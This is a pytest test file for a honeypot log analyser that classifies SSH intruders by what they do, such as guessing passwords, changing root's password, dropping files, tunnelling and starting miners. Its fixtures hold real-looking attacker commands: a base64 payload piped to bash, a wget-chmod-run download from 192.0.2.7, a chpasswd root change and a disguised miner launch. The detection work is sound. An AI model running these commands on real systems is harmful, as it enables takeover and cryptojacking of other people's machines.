import json

from helpers import DAY, KIT, event, sessions, visit

from haunt.explain import UNKNOWN, explain, hidden_script
from haunt.ghosts import build_night

HIDDEN = f'sleep 15s && cd /var/tmp; echo "{KIT}" | base64 --decode | bash'


def one(*visits, earlier=()):
    return build_night(DAY, sessions(*visits), list(earlier))


def only_ghost(*visits):
    (ghost,) = one(*visits)["ghosts"]
    return ghost


def test_someone_who_only_guesses_is_a_knocker():
    ghost = only_ghost(visit(accepted=False))
    assert (ghost["kind"], ghost["acts"], ghost["tries"]) == ("knocker", ["knock"], 1)
    assert "script" not in ghost


def test_someone_who_gets_in_and_does_nothing_is_a_peeker():
    assert only_ghost(visit())["kind"] == "peeker"


def test_someone_who_looks_around_is_a_wanderer():
    assert only_ghost(visit("uname -a", "w"))["acts"] == ["knock", "enter", "look"]


def test_changing_the_password_makes_a_locksmith():
    assert only_ghost(visit("uname", 'echo "root:Xy12ab"|chpasswd|bash'))["kind"] == "locksmith"


def test_a_file_carried_in_is_a_box():
    night = one(visit("uname", uploads=("dota.tar.gz",)))
    assert night["ghosts"][0]["kind"] == "giver"
    assert night["left"]["box"] == [2 * 3600 + 14 * 60 + 40]
    assert night["scripts"][0]["steps"][-1]["attack"] == ["T1105"]


def test_unpacking_the_miner_kit_is_digging():
    night = one(visit("uname", HIDDEN))
    assert night["ghosts"][0]["kind"] == "digger"
    assert night["left"]["dig"] == [2 * 3600 + 14 * 60 + 3]
    assert KIT not in json.dumps(night)


def test_a_write_test_is_not_a_box():
    """`echo "321" > file` once made 184 strangers look like one crew leaving files."""
    test = 'echo "321" > /var/tmp/.var03522123'
    night = one(visit(test) + [event("session.file_download", "Saved redir contents", "02:14:03")])
    assert night["ghosts"][0]["kind"] == "wanderer"
    assert night["left"]["box"] == []


def test_using_the_house_as_a_tunnel_is_walking_through():
    asked = event(
        "direct-tcpip.request", "direct-tcp connection request to x:25 from y:1", "02:14:05"
    )
    ghost = only_ghost(visit() + [asked])
    assert ghost["kind"] == "through"
    assert ghost["through"] == {"asked": 1, "port": 25, "to": {"mail": 1}}


def test_the_road_counts_every_trip_by_where_it_was_headed():
    def ask(port, at):
        return event(
            "direct-tcpip.request", f"direct-tcp connection request to x:{port} from y:1", at
        )

    asks = [ask(443, "02:14:05"), ask(80, "02:14:06"), ask(587, "02:14:07"), ask(43594, "02:20:00")]
    night = one(visit() + asks + [ask(25, "23:59:59")])
    road = night["road"]
    assert {to: sum(slots) for to, slots in road.items()} == {"web": 2, "mail": 2, "other": 1}
    assert (road["web"][26], road["other"][28], road["mail"][287]) == (2, 1, 1)
    assert night["ghosts"][0]["through"]["to"] == {"mail": 2, "other": 1, "web": 2}


def test_a_trip_with_no_port_is_counted_as_somewhere_else():
    night = one(visit() + [event("direct-tcpip.request", "nothing readable", "02:14:05")])
    assert sum(night["road"]["other"]) == 1


def test_connecting_and_leaving_is_counted_but_is_no_ghost():
    night = one([event("session.connect")])
    assert (night["ghosts"], night["totals"]["silent"]) == ([], 1)


def test_many_visits_are_one_ghost_shown_at_its_most_serious():
    ghost = only_ghost(
        visit(accepted=False, session="1" * 12, at="01:00"),
        visit("uname", 'echo "root:Xy12ab"|chpasswd', session="2" * 12, at="03:00"),
        visit("uname", session="3" * 12, at="05:00"),
    )
    assert (ghost["visits"], ghost["tries"], ghost["at"]) == (3, 3, 3 * 3600)


def test_someone_from_an_earlier_night_is_remembered():
    today = sessions(visit("uname"))
    before = {s.src_ip for s in today}
    assert build_night(DAY, today, [before, before])["ghosts"][0]["before"] == 2
    assert "before" not in build_night(DAY, today, [set()])["ghosts"][0]


def test_three_machines_with_the_same_file_are_a_crew():
    fetch = "wget http://192.0.2.7/bins.sh; chmod 777 bins.sh; sh bins.sh; rm -rf bins.sh"
    machines = [visit(fetch, visitor=c * 64, session=c * 12) for c in "abc"]
    night = one(*machines)
    assert night["crews"] == [{"machines": 3, "visits": 3}]
    assert {g["crew"] for g in night["ghosts"]} == {0}


def test_the_same_script_is_stored_once():
    assert (
        len(
            one(visit("w", visitor="a" * 64), visit("w", visitor="b" * 64, session="1" * 12))[
                "scripts"
            ]
        )
        == 1
    )


def test_only_common_guesses_are_listed():
    crowd = [
        visit(visitor=f"{i:064}", session=f"{i:012}", password="123456", accepted=False)
        for i in range(30)
    ]
    rare = visit(visitor="f" * 64, session="f" * 12, password="Amma-Birthday-1961", accepted=False)
    night = one(*crowd, rare)
    assert night["passwords"] == [["123456", 30, 30]]
    assert "Birthday" not in json.dumps(night)


def test_a_command_inside_another_is_not_told_twice():
    night = one(visit("ls -lh $(which ls)", "which ls"))
    assert [s["typed"] for s in night["scripts"][0]["steps"]] == ["ls -lh $(which ls)"]


def test_a_very_long_visit_is_cut_and_says_so():
    script = one(visit(*[f"cat /etc/file{i}" for i in range(30)] + [f"ls /{i}" for i in range(28)]))
    first = script["scripts"][0]
    assert len(first["steps"]) + first["more"] == 58


def test_an_unknown_command_is_called_unknown():
    assert explain("frobnicate --now") is UNKNOWN
    assert one(visit("frobnicate"))["scripts"][0]["steps"][0]["unknown"] is True


def test_hidden_scripts_are_read_never_guessed():
    assert "dota.tar.gz" in hidden_script(HIDDEN)
    assert hidden_script('echo "short" | base64 -d') is None
    assert hidden_script("cat " + "A" * 60) is None


def test_the_miner_disguise():
    start = "LC_ALL=C /home/admin/.dhpcd -o 192.0.2.7:443 -B >/dev/null 2>/dev/null"
    assert explain(start).act == "dig"
    assert explain("LC_ALL=C ~/.dhpcd").act == "look"
